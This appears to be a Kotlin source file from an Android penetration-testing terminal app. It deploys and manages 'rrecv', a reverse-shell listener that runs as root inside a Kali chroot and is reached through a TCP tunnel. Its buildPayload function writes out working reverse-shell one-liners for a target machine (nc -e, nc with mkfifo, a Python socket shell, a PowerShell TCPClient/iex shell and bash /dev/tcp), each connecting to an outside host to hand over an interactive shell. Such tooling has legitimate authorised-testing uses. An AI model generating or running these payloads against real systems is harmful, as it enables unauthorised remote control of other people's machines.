package com.offsec.nhterm.tools

import android.content.Context
import java.io.File

/**
 * 反弹 Shell 接收端（rrecv）的部署与启动喵。
 *
 * 背景喵：
 *   rrecv 是一个纯 Rust、零依赖的 TCP 监听端，配合手机上的
 *   SakuraFrp（或同类 TCP 隧道）使用。目标机把 shell 反弹到隧道的
 *   公网地址，隧道转到本机监听端口，rrecv 接管交互喵。
 *
 * 为什么必须在 chroot 里跑喵：
 *   rrecv 是静态 ET_EXEC 二进制，Android/Termux 宿主内核不接受；
 *   但 chroot 与宿主共享网络命名空间，所以 SakuraFrp 能直接映射
 *   chroot 内监听的端口喵。
 */
object RrecvManager {

  private const val ASSET_DIR = "rrecv"
  private const val ASSET_BIN = "rrecv"
  private const val ASSET_SRC = "receiver.rs"

  /** chroot 内的落地路径喵 */
  const val CHROOT_BIN = "/tmp/rrecv"
  const val CHROOT_SRC = "/tmp/receiver.rs"
  const val CHROOT_LOG = "/tmp/rrecv.log"

  /** 默认监听端口喵 */
  const val DEFAULT_PORT = 4444

  /**
   * 找可用的 busybox 喵。
   *
   * 为什么不用 toybox 喵：toybox 在 App 的 mount namespace 里
   * 调 mount/chroot 会静默失败，只有 busybox_nh 可靠喵。
   */
  private fun busybox(): String {
    val candidates = listOf(
      "/data/adb/ksu/bin/busybox_nh",
      "/data/adb/ksu/bin/busybox",
      "/system/xbin/busybox",
      "busybox",
    )
    for (c in candidates) {
      if (c == "busybox") return c
      if (java.io.File(c).exists()) return c
    }
    return "busybox"
  }

  /** shell 单引号转义喵 */
  private fun shQuote(s: String): String =
    "'" + s.replace("'", "'\\''") + "'"

  /**
   * 把 assets 里的 rrecv 释放到 chroot 喵。
   *
   * @return true = 已就绪（存在且可执行）喵
   */
  fun deploy(context: Context): Boolean {
    val chroot = ChrootManager.CHROOT
    val target = File(chroot, CHROOT_BIN.removePrefix("/"))

    // 已经部署过且大小一致就跳过喵
    val assetSize = runCatching {
      context.assets.open("$ASSET_DIR/$ASSET_BIN").use { it.available().toLong() }
    }.getOrDefault(0L)
    if (target.exists() && assetSize > 0 && target.length() == assetSize) {
      ensureExecutable()
      return true
    }

    // 释放二进制喵
    val ok = runCatching {
      target.parentFile?.mkdirs()
      context.assets.open("$ASSET_DIR/$ASSET_BIN").use { input ->
        target.outputStream().use { output -> input.copyTo(output, 64 * 1024) }
      }
      // 顺手放一份源码，方便用户自己重编译喵
      runCatching {
        val srcFile = File(chroot, CHROOT_SRC.removePrefix("/"))
        context.assets.open("$ASSET_DIR/$ASSET_SRC").use { input ->
          srcFile.outputStream().use { output -> input.copyTo(output) }
        }
      }
      true
    }.getOrDefault(false)

    if (!ok) return false
    ensureExecutable()
    return target.exists()
  }

  /** 补执行权限喵 */
  private fun ensureExecutable() {
    runCatching {
      NhScripts.suRaw(
        "${busybox()} chroot ${ChrootManager.CHROOT} " +
          "/bin/chmod 755 $CHROOT_BIN"
      )
    }
  }

  /**
   * 异步部署，部署完回调（主线程）喵。
   *
   * 首次打开工具时会跑一次，用户不需要手动拷贝二进制喵。
   */
  fun ensureDeployed(context: Context, onDone: ((Boolean, String) -> Unit)? = null) {
    Thread {
      val ok = deploy(context)
      val msg = if (ok) "接收端已就绪：$CHROOT_BIN" else "无法写入 $CHROOT_BIN，请确认 Kali 已挂载并有 root"
      android.os.Handler(android.os.Looper.getMainLooper()).post {
        onDone?.invoke(ok, msg)
      }
    }.start()
  }

  /** 是否已部署喵 */
  fun isDeployed(): Boolean {
    val f = File(ChrootManager.CHROOT, CHROOT_BIN.removePrefix("/"))
    return f.exists() && f.length() > 0
  }

  /**
   * 在 chroot 里后台启动 rrecv 监听喵。
   *
   * 用 setsid + nohup 让它脱离终端，这样关掉面板也不会被杀喵。
   */
  fun start(port: Int = DEFAULT_PORT): Pair<Boolean, String> {
    if (!isDeployed()) return false to "接收端还没部署"

    // PATH 必须显式给喵：chroot 里默认 PATH 会去 /system/bin 找，
    // 那些是宿主二进制，chroot 里根本不存在，sleep/cat/grep 全报
    // "cannot execute: required file not found" 喵。
    val cmd = "export PATH=/usr/bin:/bin:/usr/sbin:/sbin; " +
      "cd /tmp && setsid $CHROOT_BIN $port >$CHROOT_LOG 2>&1 </dev/null &"
    val (code, out) = NhScripts.suRaw(
      "${busybox()} chroot ${ChrootManager.CHROOT} " +
        "/usr/bin/env -i PATH=/usr/bin:/bin:/usr/sbin:/sbin /bin/bash -c " +
        shQuote(cmd)
    )

    // setsid 后台启动本身立即返回，所以看日志确认喵
    Thread.sleep(600)
    val log = readLog()
    val running = isRunning(port)
    return if (running) {
      true to "已监听端口 $port\n$log".trim()
    } else {
      false to (log.ifBlank { out.trim().ifBlank { "启动失败" } })
    }
  }

  /** 停掉监听喵 */
  fun stop(port: Int = DEFAULT_PORT): Pair<Boolean, String> {
    val (_, out) = NhScripts.suRaw(
      "${busybox()} chroot ${ChrootManager.CHROOT} " +
        "/usr/bin/env -i PATH=/usr/bin:/bin:/usr/sbin:/sbin /bin/bash -c " +
        shQuote(
          "pkill -9 -x rrecv 2>/dev/null; " +
            "fuser -k -9 $port/tcp 2>/dev/null; echo done"
        )
    )
    return true to "已停止"
  }

  /** 是否在监听喵 */
  fun isRunning(port: Int = DEFAULT_PORT): Boolean {
    val (_, out) = NhScripts.suRaw(
      "${busybox()} chroot ${ChrootManager.CHROOT} " +
        "/usr/bin/env -i PATH=/usr/bin:/bin:/usr/sbin:/sbin /bin/bash -c " + shQuote(
          "ps -ef 2>/dev/null | grep -v grep | grep -c '$CHROOT_BIN' || true"
        )
    )
    return out.trim().toIntOrNull()?.let { it > 0 } ?: false
  }

  /** 读日志喵 */
  fun readLog(): String {
    val f = File(ChrootManager.CHROOT, CHROOT_LOG.removePrefix("/"))
    if (!f.exists()) return ""
    return runCatching { f.readText().take(4000) }.getOrDefault("")
  }

  /** 当前监听端口（从进程参数里猜）喵 */
  fun currentPort(): Int = DEFAULT_PORT

  /**
   * 生成目标机要执行的反弹命令喵。
   *
   * @param host SakuraFrp 给的公网地址喵
   * @param port 公网端口喵
   * @param style bash / nc / python / powershell 喵
   */
  fun buildPayload(host: String, port: String, style: String): String {
    val h = host.trim().ifBlank { "<公网地址>" }
    val p = port.trim().ifBlank { "<端口>" }
    return when (style) {
      "nc" -> "nc -e /bin/sh $h $p"
      "nc-mkfifo" ->
        "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc $h $p > /tmp/f"
      "python" ->
        "python3 -c 'import socket,subprocess,os;s=socket.socket();" +
          "s.connect((\"$h\",$p));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);" +
          "os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
      "powershell" ->
        "\$c=New-Object Net.Sockets.TCPClient('$h',$p);" +
          "\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};" +
          "while((\$i=\$s.Read(\$b,0,\$b.Length)) -ne 0){" +
          "\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);" +
          "\$r=(iex \$d 2>&1|Out-String);\$r2=\$r+'PS '+(pwd).Path+'> ';" +
          "\$sb=([text.encoding]::ASCII).GetBytes(\$r2);" +
          "\$s.Write(\$sb,0,\$sb.Length);\$s.Flush()}"
      else -> "bash -i >& /dev/tcp/$h/$p 0>&1"
    }
  }
}
